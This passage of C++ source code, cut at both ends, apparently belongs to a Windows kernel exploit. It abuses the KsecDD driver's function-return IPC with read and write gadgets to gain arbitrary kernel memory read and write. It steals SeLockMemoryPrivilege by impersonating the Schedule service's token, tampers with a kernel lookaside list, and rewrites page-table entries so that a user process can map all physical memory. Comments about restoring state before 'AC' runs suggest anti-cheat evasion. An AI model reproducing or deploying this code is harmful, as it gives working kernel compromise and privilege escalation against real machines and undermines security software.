                table + ((address >> 18) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            if ((entry & 0x81) == 0x81) {
                const uint64_t physical = (entry & 0xFFFFFFE00000ull) +
                    (address & 0x1FFFFF);
                return physical < hyperspace_phys_limit ? base + physical : 0;
            }

            table = base + (entry & physical_mask);
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 9) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            const uint64_t physical = (entry & physical_mask) +
                (address & 0xFFF);
            return physical < hyperspace_phys_limit ? base + physical : 0;
        }

    public:
        // Fast path for callers that already own an enabled hyperspace scope.
        __forceinline size_t read_process_memory_mapped(
            uint64_t address, void* data, size_t size, uint64_t dtb,
            bool use_cached_pml4e = false) noexcept {
            if (!size || status != hyperspace_status::mapped ||
                !hyperspace_depth ||
                (has_short_lived_hyperspace() &&
                 !hyperspace_pml4e_published_))
                return 0;
            auto* output = static_cast<uint8_t*>(data);
            const uint64_t first_remaining = 0x1000 - (address & 0xFFF);
            if (size <= first_remaining) {
                const uint64_t host = use_cached_pml4e
                    ? hvtop(address, dtb, true) : hvtop(address, dtb);
                if (!host) return 0;
                copy_from_hyperspace(output,
                    reinterpret_cast<const void*>(host), size);
                return size;
            }

            size_t total = 0;
            do {
                const size_t page_remaining = static_cast<size_t>(
                    0x1000 - (address & 0xFFF));
                const size_t chunk = size < page_remaining ? size : page_remaining;
                const uint64_t host = use_cached_pml4e
                    ? hvtop(address, dtb, true) : hvtop(address, dtb);
                if (!host) break;
                memcpy(output, reinterpret_cast<const void*>(host), chunk);
                address += chunk;
                output += chunk;
                total += chunk;
                size -= chunk;
            } while (size);
            return total;
        }

        __forceinline size_t write_process_memory_mapped(
            uint64_t address, const void* data, size_t size, uint64_t dtb,
            bool use_cached_pml4e = false) noexcept {
            if (!size || status != hyperspace_status::mapped ||
                !hyperspace_depth ||
                (has_short_lived_hyperspace() &&
                 !hyperspace_pml4e_published_))
                return 0;
            auto* input = static_cast<const uint8_t*>(data);
            const uint64_t first_remaining = 0x1000 - (address & 0xFFF);
            if (size <= first_remaining) {
                const uint64_t host = use_cached_pml4e
                    ? hvtop(address, dtb, true) : hvtop(address, dtb);
                if (!host) return 0;
                copy_to_hyperspace(reinterpret_cast<void*>(host), input, size);
                return size;
            }

            size_t total = 0;
            do {
                const size_t page_remaining = static_cast<size_t>(
                    0x1000 - (address & 0xFFF));
                const size_t chunk = size < page_remaining ? size : page_remaining;
                const uint64_t host = use_cached_pml4e
                    ? hvtop(address, dtb, true) : hvtop(address, dtb);
                if (!host) break;
                memcpy(reinterpret_cast<void*>(host), input, chunk);
                address += chunk;
                input += chunk;
                total += chunk;
                size -= chunk;
            } while (size);
            return total;
        }

        __forceinline size_t read_process_memory(uint64_t address, void* data, size_t size, uint64_t dtb, bool use_cached_pml4e = false) {
            if (has_short_lived_hyperspace() &&
                status != hyperspace_status::mapped)
                return 0;
            uint8_t* out = (uint8_t*)data;
            size_t total = 0;
            const bool owns_hyperspace = status != hyperspace_status::mapped;
            if (owns_hyperspace) {
                enable_hyperspace();
                if (status != hyperspace_status::mapped) return 0;
            }
            if (size) {
                const uint64_t page_off = address & 0xFFF;
                if (size <= 0x1000 - page_off) {
                    const uint64_t phys = use_cached_pml4e
                        ? hvtop(address, dtb, true) : hvtop(address, dtb);
                    if (phys) {
                        memcpy(out, (const void*)phys, size);
                        total = size;
                    }
                    if (owns_hyperspace) disable_hyperspace();
                    return total;
                }
            }
            while (size) {
                const uint64_t page_off = address & 0xFFF;
                const size_t chunk = size < 0x1000 - page_off
                    ? size : 0x1000 - page_off;
                const uint64_t phys = use_cached_pml4e
                    ? hvtop(address, dtb, true) : hvtop(address, dtb);
                if (!phys) break;
                memcpy(out, (const void*)phys, chunk);
                address += chunk;
                out += chunk;
                total += chunk;
                size -= chunk;
            }
            if (owns_hyperspace) disable_hyperspace();
            return total;
        }

        __forceinline size_t write_process_memory(uint64_t address, const void* data, size_t size, uint64_t dtb, bool use_cached_pml4e = false) {
            if (has_short_lived_hyperspace() &&
                status != hyperspace_status::mapped)
                return 0;
            const uint8_t* src = (const uint8_t*)data;
            size_t total = 0;
            const bool owns_hyperspace = status != hyperspace_status::mapped;
            if (owns_hyperspace) {
                enable_hyperspace();
                if (status != hyperspace_status::mapped) return 0;
            }
            if (size) {
                const uint64_t page_off = address & 0xFFF;
                if (size <= 0x1000 - page_off) {
                    const uint64_t phys = use_cached_pml4e
                        ? hvtop(address, dtb, true) : hvtop(address, dtb);
                    if (phys) {
                        memcpy((void*)phys, src, size);
                        total = size;
                    }
                    if (owns_hyperspace) disable_hyperspace();
                    return total;
                }
            }
            while (size) {
                const uint64_t page_off = address & 0xFFF;
                const size_t chunk = size < 0x1000 - page_off
                    ? size : 0x1000 - page_off;
                const uint64_t phys = use_cached_pml4e
                    ? hvtop(address, dtb, true) : hvtop(address, dtb);
                if (!phys) break;
                memcpy((void*)phys, src, chunk);
                address += chunk;
                src += chunk;
                total += chunk;
                size -= chunk;
            }
            if (owns_hyperspace) disable_hyperspace();
            return total;
        }
        uint64_t hvtop_safe(uint64_t address, uint64_t directory_base) noexcept {
            if (!hyperspace_access_ready()) return 0;
            constexpr uint64_t physical_mask = 0x000FFFFFFFFFF000ull;
            constexpr uint64_t usable_mask = 1ull | (1ull << 11);
            const uint64_t base = hyperspace_ptr;
            directory_base &= physical_mask;
            if (!directory_base || !is_phys_safe(directory_base)) return 0;

            uint64_t table = base + directory_base;
            uint64_t entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 36) & 0xFF8));
            if (!(entry & usable_mask)) return 0;

            uint64_t physical = entry & physical_mask;
            if (!is_phys_safe(physical)) return 0;
            table = base + physical;
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 27) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            if ((entry & 0x81) == 0x81) {
                physical = entry & 0xFFFFC0000000ull;
                return is_phys_safe(physical)
                    ? base + physical + (address & 0x3FFFFFFF) : 0;
            }

            physical = entry & physical_mask;
            if (!is_phys_safe(physical)) return 0;
            table = base + physical;
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 18) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            if ((entry & 0x81) == 0x81) {
                physical = entry & 0xFFFFFFE00000ull;
                return is_phys_safe(physical)
                    ? base + physical + (address & 0x1FFFFF) : 0;
            }

            physical = entry & physical_mask;
            if (!is_phys_safe(physical)) return 0;
            table = base + physical;
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 9) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            physical = entry & physical_mask;
            return is_phys_safe(physical)
                ? base + physical + (address & 0xFFF) : 0;
        }
        __forceinline uint64_t hvtop(
            uint64_t address, uint64_t directory_base) noexcept {
            if (!hyperspace_access_ready()) return 0;
            constexpr uint64_t physical_mask = 0x000FFFFFFFFFF000ull;
            constexpr uint64_t usable_mask = 1ull | (1ull << 11);
            const uint64_t base = hyperspace_ptr;
            uint64_t table = base + (directory_base & physical_mask);
            uint64_t entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 36) & 0xFF8));
            if (!(entry & usable_mask)) return 0;

            table = base + (entry & physical_mask);
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 27) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            if ((entry & 0x81) == 0x81) {
                const uint64_t physical = (entry & 0xFFFFC0000000ull) +
                    (address & 0x3FFFFFFF);
                return physical < hyperspace_phys_limit ? base + physical : 0;
            }

            table = base + (entry & physical_mask);
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 18) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            if ((entry & 0x81) == 0x81) {
                const uint64_t physical = (entry & 0xFFFFFFE00000ull) +
                    (address & 0x1FFFFF);
                return physical < hyperspace_phys_limit ? base + physical : 0;
            }

            table = base + (entry & physical_mask);
            entry = *reinterpret_cast<const uint64_t*>(
                table + ((address >> 9) & 0xFF8));
            if (!(entry & usable_mask)) return 0;
            const uint64_t physical = (entry & physical_mask) +
                (address & 0xFFF);
            return physical < hyperspace_phys_limit ? base + physical : 0;
        }

        __forceinline uint64_t hvtop(
            uint64_t address, uint64_t directory_base,
            bool use_cached_pml4) noexcept {
            if (!hyperspace_access_ready()) return 0;
            if (!use_cached_pml4) return hvtop(address, directory_base);
            const uint64_t d1 = (address >> 36) & 0xFF8;
            return hvtop_from_pml4e(
                address, hyperspace_ptr, cached_dirbase[d1 >> 3].flags);
        }
        // Temporarily steal SeLockMemoryPrivilege from the Schedule service token.
        // Returns true if now impersonating with the privilege.
        static bool acquire_lock_memory_privilege() {
            if (!enable_privilege(NULL, L"SeImpersonatePrivilege") ||
                !enable_privilege(NULL, L"SeDebugPrivilege")) {
                release_lock_memory_privilege();
                return false;
            }
            HANDLE tok = NULL;
            if (!open_service_token(L"Schedule", &tok)) {
                release_lock_memory_privilege();
                return false;
            }
            if (!enable_privilege(tok, L"SeLockMemoryPrivilege") ||
                !impersonate_token(tok)) {
                CloseHandle(tok);
                release_lock_memory_privilege();
                return false;
            }
            CloseHandle(tok);
            return true;
        }


        typedef NTSTATUS(NTAPI* NtAllocateVirtualMemoryEx_t)(
            HANDLE ProcessHandle,
            PVOID* BaseAddress,
            PSIZE_T RegionSize,
            ULONG AllocationType,
            ULONG PageProtection,
            PMEM_EXTENDED_PARAMETER ExtendedParameters,
            ULONG ExtendedParameterCount
            );

        static void* alloc_nonpaged_64k(HANDLE process) {
            auto pNtAlloc = (NtAllocateVirtualMemoryEx_t)
                GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtAllocateVirtualMemoryEx");
            if (!pNtAlloc) return nullptr;

            MEM_EXTENDED_PARAMETER param = {};
            param.Type = MemExtendedParameterAttributeFlags;
            param.ULong64 = MEM_EXTENDED_PARAMETER_NONPAGED;

            PVOID base = nullptr;
            SIZE_T size = 65536;

            return pNtAlloc(process, &base, &size,
                MEM_RESERVE | MEM_COMMIT | 0x20400000,
                PAGE_READWRITE, &param, 1) == 0 ? base : nullptr;
        }

        // Revert impersonation and strip the privileges used to acquire it.
        static void release_lock_memory_privilege() {
            RevertToSelf();
            disable_privilege(NULL, L"SeDebugPrivilege");
            disable_privilege(NULL, L"SeImpersonatePrivilege");
        }

    private:
        ServerSilo* silo{};
        HANDLE m_device{};
        BOOL m_initialized{};
        bool token_failure_reported_{};
        ULONG_PTR m_kernel_base{};
        ULONG_PTR m_ksec_base{};
        DWORD m_read_gadget_offset{};
        DWORD m_write_gadget_offset{};
        DWORD m_lookaside_offset{};
        DWORD m_ret0_offset{};
        DWORD m_ptov_offset{};
        DWORD m_pid_offset{};
        DWORD m_debug_port_offset{};
        DWORD m_image_name_fn_offset{};
        DWORD m_create_time_fn_offset{};
        DWORD m_parent_pid_fn_offset{};
        DWORD m_loaded_module_list_offset{};
        DWORD m_initial_system_process_offset{};
        DWORD m_process_peb_offset{};
        kernel_thread_layout_info kernel_thread_layout_{};

        ULONG_PTR m_read_gadget_addr{};
        ULONG_PTR m_write_gadget_addr{};
        ULONG_PTR m_lookaside_addr{};
        ULONG_PTR m_ret0_addr{};
        ULONG_PTR m_ptov_addr{};

        int64_t vtop_kernelvar1{};
        int64_t vtop_kernelvar2{};

        uint64_t kernelhyperspace_ptr{};
        uint64_t system_eprocess{};

        uintptr_t parent_pid{};

        // Cached EPROCESS field offsets (set once after setup, never change)
        uint32_t m_eprocess_pid_off{};
        uint32_t m_eprocess_flink_off{};
        int32_t m_eprocess_peb_off{};
        int32_t m_eprocess_objtable_off{};
        int32_t m_eprocess_image_name_off{};
        int32_t m_eprocess_create_time_off{};
        int32_t m_eprocess_parent_pid_off{};

        // Inline PFN checker state — for is_phys_safe() during active hyperspace
        struct pfn_check_state {
            uint64_t pfn_base{};       // MmPfnDatabase kernel VA
            uint32_t entry_size{};     // sizeof(_MMPFN), hardcoded 48
            uint32_t ploc_offset{};    // byte offset of PageLocation container (0x22)
            uint32_t ploc_bit{};       // bit position within container (0)
            uint32_t ploc_len{};       // bit width (3)
            bool ready{};
        } pfn_check_{};

        // PDPT PFN lock — stalls MmCopyMemory on the PDPT page so the
        // identity-map entries are never observable while hyperspace is live.
        struct hyperspace_lock_state {
            uint64_t pdpt_pfn_lock_va{};   // kernel VA of MMPFN+0x18 for PDPT page
            bool ready{};
            bool held{};
        } hs_lock_{};

        bool init_hyperspace_locks() noexcept {

            if (hs_lock_.ready) return true;
            if (!pfn_check_.ready || !pdptes_phys || !bitmap_backend_ready())
                return false;

            uint64_t pdpt_pfn = pdptes_phys >> 12;
            hs_lock_.pdpt_pfn_lock_va = pfn_check_.pfn_base + pdpt_pfn * 48 + 0x18;

            uint64_t u4_va = pfn_check_.pfn_base + pdpt_pfn * 48 + 0x28;
            uint64_t u4 = 0;
            if (!bitmap_kread(u4_va, &u4, 8)) return false;
            if (!((u4 >> 54) & 1)) return false;

            hs_lock_.ready = true;
            return true;
        }

        void acquire_hyperspace_locks() noexcept {
            return;
            if (!hs_lock_.ready || hs_lock_.held) return;
            for (;;) {
                uint64_t val = 0;
                bitmap_kread(hs_lock_.pdpt_pfn_lock_va, &val, 8);
                if ((int64_t)val < 0) { YieldProcessor(); continue; }
                uint64_t desired = val | (1ULL << 63);
                uint64_t observed = 0;
                if (bitmap_compare_exchange_u64(hs_lock_.pdpt_pfn_lock_va,
                        val, desired, system_dtb, &observed))
                    break;
            }
            hs_lock_.held = true;
        }

        void release_hyperspace_locks() noexcept {
            return;
            if (!hs_lock_.ready || !hs_lock_.held) return;
            for (;;) {
                uint64_t val = 0;
                bitmap_kread(hs_lock_.pdpt_pfn_lock_va, &val, 8);
                uint64_t desired = val & ~(1ULL << 63);
                uint64_t observed = 0;
                if (bitmap_compare_exchange_u64(hs_lock_.pdpt_pfn_lock_va,
                        val, desired, system_dtb, &observed))
                    break;
            }
            hs_lock_.held = false;
        }

        // Unconditionally clear bit 63 of the PDPT PFN's MMPFN.u2 via bitmap
        // backend, regardless of the user-mode hs_lock_.held flag.  Prevents an
        // orphaned kernel spinlock if the process exits between acquire/release
        // (the root cause of DPC_WATCHDOG_VIOLATION BSODs in MiDeleteLargeUserPde).
        void force_release_hyperspace_locks() noexcept {
            return;
            if (!hs_lock_.ready) { hs_lock_.held = false; return; }
            if (!bitmap_backend_ready()) { hs_lock_.held = false; return; }
            for (;;) {
                uint64_t val = 0;
                if (!bitmap_kread(hs_lock_.pdpt_pfn_lock_va, &val, 8)) break;
                if ((int64_t)val >= 0) break;
                uint64_t desired = val & ~(1ULL << 63);
                uint64_t observed = 0;
                if (bitmap_compare_exchange_u64(hs_lock_.pdpt_pfn_lock_va,
                        val, desired, system_dtb, &observed))
                    break;
            }
            hs_lock_.held = false;
        }

        static constexpr int err_lsa_connect = -1;
        static constexpr int err_handle_not_set = -2;
        static constexpr int err_bsod_fix = -3;
        static constexpr int err_disconnect = -4;
        static constexpr int err_system_eprocess = -5;
        static constexpr int err_system_cr3 = -6;
        static constexpr int err_virtual_cr3 = -7;
        static constexpr int err_vtop_vars = -8;
        static constexpr int err_empty_entries = -9;
        static constexpr int err_parent_cr3 = -10;
        static constexpr int err_activelink_offset = -11;
        static constexpr int err_pdpte_phys = -12;
        static constexpr int err_no_parent_slot = -13;
        static constexpr int silo_success = 0;

    public:
        uint64_t resolve_handle_entry(HANDLE h, uint64_t pid, HANDLE_TABLE_ENTRY& out_entry) {
            constexpr uint64_t entry_size = sizeof(HANDLE_TABLE_ENTRY);
            constexpr uint64_t entries_per_page = 256;
            constexpr uint64_t entry_mask = entries_per_page - 1;

            uint64_t table_code = get_process_table_code(pid);
            uint64_t level = table_code & 3ULL;
            uint64_t base = table_code & ~3ULL;
            uint64_t index = ((uint64_t)h) >> 2;
            uint64_t entry_addr = 0;

            if (level == 0) {
                entry_addr = base + index * entry_size;
            }
            else if (level == 1) {
                uint64_t dir = 0;
                read_process_memory(base + (index >> 8) * 8, &dir, 8, system_dtb);
                if (!dir) return 0;
                entry_addr = dir + (index & entry_mask) * entry_size;
            }
            else if (level == 2) {
                uint64_t dir2 = 0, dir1 = 0;
                read_process_memory(base + (index >> 16) * 8, &dir2, 8, system_dtb);
                if (!dir2) return 0;
                read_process_memory(dir2 + ((index >> 8) & entry_mask) * 8, &dir1, 8, system_dtb);
                if (!dir1) return 0;
                entry_addr = dir1 + (index & entry_mask) * entry_size;
            }
            else {
                return 0;
            }

            out_entry = {};
            if (!read_process_memory(entry_addr, &out_entry, sizeof(out_entry), system_dtb))
                return 0;
            return entry_addr;
        }

    private:
        void cache_eprocess_offsets() {
            auto raw_pid = 0L;
            read_process_memory(m_pid_offset + m_kernel_base + 3, &raw_pid, sizeof(raw_pid), system_dtb);
            m_eprocess_pid_off = raw_pid;
            m_eprocess_flink_off = raw_pid + 8;

            auto raw_dbgport = 0L;
            read_process_memory(m_debug_port_offset + m_kernel_base + 3, &raw_dbgport, sizeof(raw_dbgport), system_dtb);
            m_eprocess_peb_off = raw_dbgport - 0x28;
            m_eprocess_objtable_off = raw_dbgport - 8;

            int32_t raw = 0;
            read_process_memory(m_image_name_fn_offset + m_kernel_base + 3, &raw, sizeof(raw), system_dtb);
            m_eprocess_image_name_off = raw;
            read_process_memory(m_create_time_fn_offset + m_kernel_base + 3, &raw, sizeof(raw), system_dtb);
            m_eprocess_create_time_off = raw;
            read_process_memory(m_parent_pid_fn_offset + m_kernel_base + 3, &raw, sizeof(raw), system_dtb);
            m_eprocess_parent_pid_off = raw;
        }

        [[nodiscard]] uint64_t find_eprocess(uint64_t target_pid) {
            uint64_t sys_process = get_system_eprocess();
            auto curr = sys_process;

            do {
                uint64_t flink = 0;
                read_process_memory(curr + m_eprocess_flink_off, &flink, sizeof(flink), system_dtb);
                auto eprocess = flink - m_eprocess_flink_off;
                uint64_t pid = 0;
                read_process_memory(eprocess + m_eprocess_pid_off, &pid, sizeof(pid), system_dtb);
                if (pid == target_pid)
                    return eprocess;
                curr = eprocess;
            } while (curr != sys_process);
            return 0;
        }

        uint64_t get_system_eprocess() {
            if (!system_eprocess) {
                std::vector<uint8_t> buf(0x2000000);
                NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)64, buf.data(), (ULONG)buf.size(), 0);
                auto info = (SYSTEM_HANDLE_INFORMATION_EX*)buf.data();
                for (ULONG_PTR i = 0; i < info->NumberOfHandles; i++) {
                    auto& h = info->Handles[i];
                    if ((ULONG_PTR)h.UniqueProcessId == 4) {
                        system_eprocess = (uint64_t)h.Object;
                        return system_eprocess;
                    }
                }
            }
            return system_eprocess;
        }

        uint64_t mm_get_virtual_for_physical(uint64_t phys) {
            uint64_t rax = phys;
            rax >>= 0xC;
            uint64_t rdx = rax + rax * 2;
            rdx += rdx;
            rax = vtop_kernelvar1;
            rax = rkm(rax + rdx * 8);
            rax <<= 0x19;
            rdx = vtop_kernelvar2;
            rdx <<= 0x19;
            uint32_t ecx = (uint32_t)phys & 0xFFF;
            rax -= rdx;
            rax = (int64_t)rax >> 0x10;
            rax += ecx;
            return rax;
        }

        uint64_t vtop(uint64_t Address, uint64_t CR3) {
            int PML4Index = (Address >> 39) & 511;
            int PDPTIndex = (Address >> 30) & 511;
            int PDIndex = (Address >> 21) & 511;
            int PTIndex = (Address >> 12) & 511;

            pml4e_64 PML4E{};
            auto tmp = rkm(kernelhyperspace_ptr + (CR3 + PML4Index * 8));
            memcpy(&PML4E, &tmp, sizeof(tmp));
            if (!PML4E.present) return 0;

            pdpte_64 PDPTE{};
            tmp = rkm(kernelhyperspace_ptr + ((PML4E.page_frame_number << 12) + PDPTIndex * 8));
            memcpy(&PDPTE, &tmp, sizeof(tmp));
            if (!PDPTE.present) return 0;
            if (PDPTE.large_page)
                return (((pdpte_1gb_64*)&PDPTE)->page_frame_number << 30) + (Address & 0x3FFFFFFF);

            pde_64 PDE{};
            tmp = rkm(kernelhyperspace_ptr + ((PDPTE.page_frame_number << 12) + PDIndex * 8));
            memcpy(&PDE, &tmp, sizeof(tmp));
            if (!PDE.present) return 0;
            if (PDE.large_page)
                return (((pde_2mb_64*)&PDE)->page_frame_number << 21) + (Address & 0x1FFFFF);

            pte_64 PTE{};
            tmp = rkm(kernelhyperspace_ptr + ((PDE.page_frame_number << 12) + PTIndex * 8));
            memcpy(&PTE, &tmp, sizeof(tmp));
            if (!PTE.present) return 0;

            return (PTE.page_frame_number << 12) + (Address & 0xFFF);
        }

        DWORD silo_process() {
            if (!connect())
                return err_lsa_connect;
            if (!is_connected())
                return err_handle_not_set;

            uint64_t la_snap[6]{};
            // Snapshot the pristine lookaside — SLIST head first — before any of our
            // writes; the parent replays it through hyperspace after the child dies
            // so the list is fully patched back before AC runs.
            la_snap[4] = rkm(m_lookaside_addr);
            la_snap[5] = rkm(m_lookaside_addr + 8);
            la_snap[0] = rkm(m_lookaside_addr + 0x10);
            wkm(m_lookaside_addr + 0x10, (la_snap[0] & 0xFFFFFFFF00000000ULL) | 0xFFFFFFFFULL);
            la_snap[1] = rkm(m_lookaside_addr + 0x14);
            la_snap[2] = rkm(m_lookaside_addr + 0x1C);
            la_snap[3] = rkm(m_lookaside_addr + 0x50);

            vtop_kernelvar1 = rkm(m_ptov_addr + 16);
            vtop_kernelvar2 = rkm(m_ptov_addr + 0x20 + 2);
            if (!vtop_kernelvar1 || !vtop_kernelvar2) {
                restore_lookaside_gadget(la_snap);
                disconnect();
                return err_vtop_vars;
            }

            auto sys_process = get_system_eprocess();
            if (!sys_process) {
                restore_lookaside_gadget(la_snap);
                disconnect();
                return err_system_eprocess;
            }
            auto system_cr3 = rkm(sys_process + 0x28) & 0xFFFFFFFFFFFFF000;
            if (!system_cr3) {
                restore_lookaside_gadget(la_snap);
                disconnect();
                return err_system_cr3;
            }
            auto dirbase_va = mm_get_virtual_for_physical(system_cr3);
            if (!dirbase_va) {
                restore_lookaside_gadget(la_snap);
                disconnect();
                return err_virtual_cr3;
            }

            uint64_t highest_empty_pfn = 0;
            uint64_t highest_index = 0;
            pml4e_64 copy_bits{};
            for (unsigned int i = 500; i < 512; i++) {
                pml4e_64 pml4e{};
                auto x = rkm(dirbase_va + (i * 8));
                memcpy(&pml4e, &x, sizeof(x));

                if (pml4e.present) {
                    auto pdpt_pfn = pml4e.page_frame_number << 12;
                    auto pdpt_pfn_va = mm_get_virtual_for_physical(pdpt_pfn);
                    if (!pdpt_pfn_va || !(pdpt_pfn_va & 0x800000000000))
                        continue;

                    int empty = 0;
                    for (unsigned int j = 0; j < 512; j++) {
                        pdpte_1gb_64 pdpte{};
                        auto tmp = mm_get_virtual_for_physical(pdpt_pfn + (j * 8));
                        if (!tmp || !(tmp & 0x800000000000))
                            continue;
                        x = rkm(tmp);
                        memcpy(&pdpte, &x, 8);
                        if (!pdpte.present)
                            empty++;
                    }

                    if (empty >= 511) {
                        highest_empty_pfn = pml4e.page_frame_number;
                        highest_index = i;
                        copy_bits = pml4e;
                    }
                }
            }

            if (!highest_empty_pfn || !highest_index) {
                restore_lookaside_gadget(la_snap);
                disconnect();
                return err_empty_entries;
            }

            // Save original PDPTE values so we can restore them 1:1 in cleanup
            uint64_t saved_pdptes[256]{};

            {
                auto pdpt_pfn = highest_empty_pfn << 12;
                for (unsigned int i = 0; i < 256; i++) {
                    auto pdpt_pfn_va = mm_get_virtual_for_physical(pdpt_pfn + (i * 8));
                    saved_pdptes[i] = rkm(pdpt_pfn_va);

                    pdpte_1gb_64 PDPTE{};
                    PDPTE.present = true;
                    PDPTE.write = true;
                    PDPTE.supervisor = true;
                    PDPTE.accessed = true;
                    PDPTE.dirty = true;
                    PDPTE.large_page = true;
                    PDPTE.page_frame_number = i;
                    PDPTE.execute_disable = true;
                    uintptr_t pdpte_i{};
                    memcpy(&pdpte_i, &PDPTE, sizeof(PDPTE));

                    wkm(pdpt_pfn_va, pdpte_i);
                    rkm(pdpt_pfn_va);
                }
            }

            kernelhyperspace_ptr = canonicalize_address(uint64_t(highest_index) << 39);

            // --- Begin region protected by cleanup_kernel ---
            DWORD silo_result = silo_success;
            uint64_t parent_cr3 = 0;
            uint64_t custom_pdpte_phys = 0;
            uint64_t parent_highest_index = 0;

            {
                auto curr = sys_process;
                auto pid_offset_eprocess = (uint32_t)rkm(m_pid_offset + m_kernel_base + 3);
                if (!pid_offset_eprocess) {
                    silo_result = err_activelink_offset;
                    goto cleanup_kernel;
                }
                auto flink_offset_eprocess = pid_offset_eprocess + 0x8;

                do {
                    auto flink = rkm(curr + flink_offset_eprocess);
                    auto eprocess = flink - flink_offset_eprocess;
                    uint64_t pid = rkm(eprocess + pid_offset_eprocess);
                    if (pid == parent_pid) {
                        uint64_t cr3 = rkm(eprocess + 0x28);
                        cr3 = cr3 & 0xFFFFFFFFFFFFF000;
                        parent_cr3 = cr3;
                        break;
                    }
                    curr = eprocess;
                } while (curr != sys_process);

                if (!parent_cr3) {
                    silo_result = err_parent_cr3;
                    goto cleanup_kernel;
                }

                auto tmp_ptr_to_read = vtop((uintptr_t)&pdptes, parent_cr3);
                auto real_pdptes = rkm(tmp_ptr_to_read + kernelhyperspace_ptr);
                custom_pdpte_phys = vtop((uintptr_t)real_pdptes, parent_cr3);

                if (!custom_pdpte_phys) {
                    silo_result = err_pdpte_phys;
                    goto cleanup_kernel;
                }

                auto parent_dirbase_va = kernelhyperspace_ptr + parent_cr3;

                wkm(kernelhyperspace_ptr + custom_pdpte_phys, parent_cr3);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 8), system_cr3);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 16), custom_pdpte_phys);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 24), la_snap[0]);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 32), la_snap[1]);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 40), la_snap[2]);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 48), la_snap[3]);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 56), la_snap[4]);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 64), la_snap[5]);
                wkm(kernelhyperspace_ptr + (custom_pdpte_phys + 72), kLookasideHeadBackupMagic);

                constexpr unsigned int start = 250;
                constexpr unsigned int end = 256;

                for (unsigned int i = start; i < end; i++) {
                    auto x = rkm(parent_dirbase_va + (i * 8));
                    if (x)
                        continue;

                    pml4e_64 pml4e = copy_bits;
                    pml4e.supervisor = 1;
                    pml4e.page_frame_number = custom_pdpte_phys >> 12;
                    pml4e.execute_disable = true;

                    memcpy(&x, &pml4e, sizeof(x));
                    rkm(parent_dirbase_va + (i * 8));
                    wkm(parent_dirbase_va + (i * 8), x);
                    rkm(parent_dirbase_va + (i * 8));
                    parent_highest_index = i;
                    break;
                }

                if (!parent_highest_index) {
                    silo_result = err_no_parent_slot;
                    goto cleanup_kernel;
                }
            }

        cleanup_kernel:
            // Always restore kernel PDPTEs to their original values (1:1)
            {
                auto pdpt_pfn = highest_empty_pfn << 12;
                for (unsigned int i = 0; i < 256; i++) {
                    auto pdpt_pfn_va = mm_get_virtual_for_physical(pdpt_pfn + (i * 8));
                    wkm(pdpt_pfn_va, saved_pdptes[i]);
                    rkm(pdpt_pfn_va);
                }
            }

            // Failure: parent has no hyperspace. Last gadget uses, Depth written last.
            // Success: leave poisoned; parent restores through hyperspace after we die.
            if (silo_result != silo_success) {
                restore_lookaside_gadget(la_snap);
                disconnect();
                return silo_result;
            }

            if (!disconnect()) {
                restore_lookaside_gadget(la_snap);
                return err_disconnect;
            }

            return silo_success + parent_highest_index;
        }

        void restore_lookaside_gadget(const uint64_t snap[6]) {
            // Best-effort in-child restore: every write is itself a gadget use and
            // the depth must stay poisoned until the final write, so the parent
            // performs the authoritative restore through hyperspace.
            wkm(m_lookaside_addr, snap[4]);
            wkm(m_lookaside_addr + 8, snap[5]);
            wkm(m_lookaside_addr + 0x14, snap[1]);
            wkm(m_lookaside_addr + 0x1C, snap[2]);
            wkm(m_lookaside_addr + 0x50, snap[3]);
            uint32_t depth_dword = sanitize_lookaside_depth((uint32_t)snap[0]);
            wkm(m_lookaside_addr + 0x10, ((uint64_t)(uint32_t)snap[1] << 32) | depth_dword);
        }

        BOOL is_connected() { return this->m_device != NULL; }

        BOOL connect() {
            BOOL bResult = FALSE;
            if (!this->set_lsa_initialized_event(KSEC_EVENT_NAME_U)) goto exit;
            if (!this->open_device(DD_KSEC_DEVICE_NAME_U, &this->m_device)) goto exit;
            if (!this->ioctl_connect_lsa()) goto exit;
            bResult = TRUE;
        exit:
            return bResult;
        }

        BOOL disconnect() {
            if (!this->m_device)
                return TRUE;
            NTSTATUS status = NtClose(this->m_device);
            if (!NT_SUCCESS(status))
                return FALSE;
            this->m_device = NULL;
            return TRUE;
        }

        ULONG64 rkm(IN ULONG_PTR Address) {
            FUNCTION_RETURN fr = { 0 };
            SET_FUNCTION_RETURN_REQ req = { 0 };
            if (!this->check_initialized())
                return FALSE;

            fr.Function = (PVOID)this->m_read_gadget_addr;
            fr.Argument = (PVOID)&fr.UNK1;
            fr.UNK1 = (PVOID)(Address - 0x2078);
            fr.UNK2 = (PVOID)0x0;
            fr.UNK3 = (PVOID)0x0;
            fr.UNK4 = (LPVOID)0;
            fr.UNK5 = (LPVOID)0;
            fr.UNK6 = (LPVOID)0;
            fr.UNK7 = (LPVOID)0;

            req.FunctionReturn = &fr;
            if (!this->ioctl_ipc_set_function_return(&req))
                return FALSE;
            return (ULONG64)fr.UNK3;
        }

        BOOL wkm(IN ULONG_PTR Address, IN UINT64 Value) {
            FUNCTION_RETURN fr = { 0 };
            SET_FUNCTION_RETURN_REQ req = { 0 };
            if (!this->check_initialized())
                return FALSE;

